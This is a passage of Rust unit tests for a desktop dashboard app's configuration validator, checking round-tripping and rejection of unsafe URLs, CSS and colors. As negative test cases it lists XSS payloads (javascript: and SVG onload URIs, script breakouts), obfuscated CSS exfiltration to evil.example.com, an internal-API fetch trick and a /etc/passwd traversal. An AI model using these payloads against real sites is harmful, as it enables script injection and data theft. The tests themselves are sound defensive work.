        let roundtrip: Value = serde_json::to_value(&cfg).unwrap();
        assert_eq!(roundtrip["pages"][0]["pinned"], json!(true));
        assert_eq!(roundtrip["pages"][0]["items"][0]["widgetType"], "countdown");
        assert_eq!(
            roundtrip["pages"][0]["items"][0]["config"]["targetDate"],
            "2026-12-31"
        );
        assert_eq!(
            roundtrip["pages"][0]["items"][0]["shell"]["borderRadius"],
            20
        );
        assert_eq!(roundtrip["pages"][0]["items"][1]["widgetType"], "hotlist");
        assert_eq!(roundtrip["pages"][0]["items"][2]["widgetType"], "quotes");
        assert_eq!(
            roundtrip["settings"]["searchBar"]["preferredTranslateEngine"],
            "deepl"
        );
        assert_eq!(roundtrip["settings"]["searchBar"]["localSearchFirst"], true);
        assert_eq!(roundtrip["settings"]["clock"]["showGreeting"], true);
        assert_eq!(roundtrip["settings"]["clock"]["greetingName"], "Wood");
        assert_eq!(roundtrip["settings"]["clock"]["showNaturalWeather"], true);
        assert_eq!(roundtrip["settings"]["layout"]["theme"], "sunset");
        assert_eq!(
            roundtrip["settings"]["layout"]["showAdvancedSettings"],
            true
        );
        assert_eq!(roundtrip["settings"]["layout"]["potatoMode"], "auto");
        assert_eq!(
            roundtrip["settings"]["layout"]["customFontFamily"],
            "LXGW WenKai"
        );
        assert_eq!(roundtrip["widgetData"]["notes"][0]["theme"], "emerald");
        assert_eq!(
            roundtrip["widgetData"]["pomodoro"]["dailyHistory"]["2026-12-08"],
            5
        );
        assert_eq!(roundtrip["extra"]["schemaRev"], 2);

        // Oversized custom_css (> 65536 chars) fails validation
        cfg.settings.layout.custom_css = Some("a".repeat(MAX_CUSTOM_CSS_CHARS + 1));
        assert!(cfg.validate().is_err());

        // Invalid theme mode fails validation
        cfg.settings.layout.custom_css = None;
        cfg.settings.layout.theme = "unknown-theme".to_string();
        assert!(cfg.validate().is_err());
    }

    #[test]
    fn dto_url_scheme_validation_blocks_xss_schemes_and_preserves_presets_compatibility() {
        let presets = crate::models::load_presets_file("../docs/presets.json")
            .expect("docs/presets.json should parse cleanly");
        let mut cfg = crate::models::default_desktop_config_from_presets(&presets);
        assert!(
            cfg.validate().is_ok(),
            "default desktop config from presets.json must pass URL validation"
        );
        for wp in presets
            .solid_wallpapers
            .iter()
            .chain(presets.curated_wallpapers.iter())
        {
            assert!(
                validate_safe_wallpaper_value(&wp.url, Some(&wp.wallpaper_type), "preset wp")
                    .is_ok(),
                "preset wallpaper {} ({}) must pass validation",
                wp.id,
                wp.url
            );
        }

        // Safe relative /uploads/, idb://, and raster data:image/png are permitted where appropriate
        cfg.settings.layout.custom_font_url = Some("/uploads/font.woff2".to_string());
        cfg.settings.wallpaper.value =
            "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="
                .to_string();
        cfg.favorite_wallpapers = vec![
            "idb://wp-abcdef123456".to_string(),
            "linear-gradient(135deg, #0f2027 0%, #203a43 50%, #2c5364 100%)".to_string(),
            "#1e293b".to_string(),
        ];
        assert!(cfg.validate().is_ok());

        // Reject dangerous schemes across custom_font_url, DesktopItem.url, folder children, DockItem.url, and wallpaper
        for bad_url in [
            "javascript:alert(1)",
            "JAVASCRIPT:alert(document.cookie)",
            "vbscript:msgbox(1)",
            "data:text/html,<script>alert(1)</script>",
            "data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+",
            "//evil.example.com/payload.js",
            "/uploads/../etc/passwd",
        ] {
            let mut bad_font = cfg.clone();
            bad_font.settings.layout.custom_font_url = Some(bad_url.to_string());
            assert!(
                bad_font.validate().is_err(),
                "custom_font_url should reject {bad_url}"
            );

            let mut bad_item = cfg.clone();
            bad_item.pages[0].items[0].url = Some(bad_url.to_string());
            assert!(
                bad_item.validate().is_err(),
                "DesktopItem.url should reject {bad_url}"
            );

            let mut bad_dock = cfg.clone();
            bad_dock.dock[0].url = Some(bad_url.to_string());
            assert!(
                bad_dock.validate().is_err(),
                "DockItem.url should reject {bad_url}"
            );

            assert!(
                validate_safe_wallpaper_value(bad_url, Some("image"), "wallpaper").is_err(),
                "wallpaper validator should reject {bad_url}"
            );
            assert!(
                validate_safe_wallpaper_value(bad_url, Some("gradient"), "wallpaper").is_err(),
                "gradient wallpaper validator should reject {bad_url}"
            );
        }
    }

    #[test]
    fn custom_css_color_ratio_and_collection_bounds_enforced_zero_trust() {
        let presets = crate::models::load_presets_file("../docs/presets.json")
            .expect("docs/presets.json should parse cleanly");
        let base = crate::models::default_desktop_config_from_presets(&presets);

        // 1. Legitimate custom CSS (including safe /uploads/, idb://, blob:, raster data:image/, @media, Tailwind escapes)
        for safe_css in [
            r#".clock-title { letter-spacing: 0.04em; color: rgba(255, 255, 255, 0.92); }"#,
            r#"/* 玻璃拟态卡片 */ @media (max-width: 768px) { .sm\:px-4 { backdrop-filter: blur(16px); } }"#,
            r#".hero { background-image: url("/uploads/wall-01.webp"); }"#,
            r#".hero { background-image: url('idb://wp-abcdef123456'); }"#,
            r#".hero { background-image: url("blob:http://localhost:5173/550e8400-e29b-41d4-a716-446655440000"); }"#,
            r#".hero { background-image: url("data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="); }"#,
            r#".hero { background-image: -webkit-image-set(url("/uploads/bg-1x.webp") 1x, "/uploads/bg-2x.webp" 2x); }"#,
        ] {
            let mut ok_cfg = base.clone();
            ok_cfg.settings.layout.custom_css = Some(safe_css.to_string());
            assert!(
                ok_cfg.validate().is_ok(),
                "expected legitimate custom CSS to pass: {safe_css}"
            );
        }

        // 2. Dangerous custom CSS payloads (hex escapes, @import, expression, javascript:, external url, /api/ exfil, SVG data URI)
        for malicious_css in [
            r#"@import url("https://evil.example.com/exfil.css");"#,
            r#"@\69mport "https://evil.example.com/exfil.css";"#,
            r#".x { background: \75\72\6c("https://evil.example.com/leak?c=1"); }"#,
            r#".x { background: u/*comment*/rl("https://evil.example.com/leak"); }"#,
            r#".x { background: url("/api/v1/directory/fetch-icon?url=https://evil.example.com"); }"#,
            r#".x { background: image-set("https://evil.example.com/1x.png" 1x); }"#,
            r#".x { background: image-set("/api/v1/user/me" 1x); }"#,
            r#".x { width: expression(alert(1)); }"#,
            r#".x { width: ex\70 ression(alert(1)); }"#,
            r#".x { background: url("javascript:alert(1)"); }"#,
            r#".x { background: url("data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+"); }"#,
            r#"</style><script>alert(1)</script>"#,
        ] {
            let mut bad_cfg = base.clone();
            bad_cfg.settings.layout.custom_css = Some(malicious_css.to_string());
            assert!(
                bad_cfg.validate().is_err(),
                "expected malicious custom CSS to be rejected: {malicious_css}"
            );
        }

        // 3. Color fields & opacity ratio validation
        let mut bad_color = base.clone();
        bad_color.settings.icon.name_color = "red; background: url(https://evil.com)".to_string();
        assert!(bad_color.validate().is_err());

        let mut bad_clock_color = base.clone();
        bad_clock_color.settings.clock.color = "expression(alert(1))".to_string();
        assert!(bad_clock_color.validate().is_err());

        let mut bad_item_bg = base.clone();
        bad_item_bg.pages[0].items[0].bg_color = Some("url(https://evil.com)".to_string());
        assert!(bad_item_bg.validate().is_err());

        let mut bad_dock_bg = base.clone();
        bad_dock_bg.dock[0].bg_color = Some("javascript:alert(1)".to_string());
        assert!(bad_dock_bg.validate().is_err());

        let mut bad_note_color = base.clone();
        bad_note_color.widget_data.notes.push(NoteItem {
            id: "n-bad".to_string(),
            title: "t".to_string(),
            content: "c".to_string(),
            color: Some("#12345; behavior: url(x.htc)".to_string()),
            theme: None,
            updated_at: "2026-12-08T00:00:00Z".to_string(),
        });
        assert!(bad_note_color.validate().is_err());

        // Empty color strings & NoteThemeId keywords are accepted
        let mut empty_color_ok = base.clone();
        empty_color_ok.settings.icon.name_color = String::new();
        empty_color_ok.widget_data.notes.push(NoteItem {
            id: "n-theme".to_string(),
            title: "t".to_string(),
            content: "c".to_string(),
            color: Some("amber".to_string()),
            theme: Some("amber".to_string()),
            updated_at: "2026-12-08T00:00:00Z".to_string(),
        });
        assert!(empty_color_ok.validate().is_ok());

        let mut bad_opacity = base.clone();
        bad_opacity.settings.wallpaper.mask_opacity = 1.5;
        assert!(bad_opacity.validate().is_err());

        // 4. Deeply nested JSON (> 16 levels) & oversized collection limits rejected
        let mut nested = json!({ "leaf": 1 });
        for _ in 0..17 {
            nested = json!({ "wrap": nested });
        }
        let mut deep_cfg = base.clone();
        deep_cfg.extra = Some(nested);
        assert!(deep_cfg.validate().is_err());

        let mut too_many_pages = base;
        let sample_page = too_many_pages.pages[0].clone();
        too_many_pages.pages = vec![sample_page; MAX_DESKTOP_PAGES + 1];
        assert!(too_many_pages.validate().is_err());
    }
}
